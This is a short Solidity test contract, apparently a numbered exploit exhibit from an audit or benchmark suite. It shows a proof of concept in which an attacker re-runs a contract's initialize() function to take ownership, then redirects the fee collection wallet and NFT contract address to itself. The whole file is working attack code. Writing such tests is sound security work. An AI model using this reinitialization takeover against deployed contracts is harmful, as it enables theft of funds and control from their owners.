// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);

        vm.prank(attacker);
        bool ok = _bypass("reinitialize", address(blueprint), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialize did not succeed");

        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");

        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not seized");

        vm.prank(attacker);
        blueprint.setNFTContractAddress(attacker);
        assertEq(blueprint.nftContractAddress(), attacker, "NFT contract not seized");
    }
}
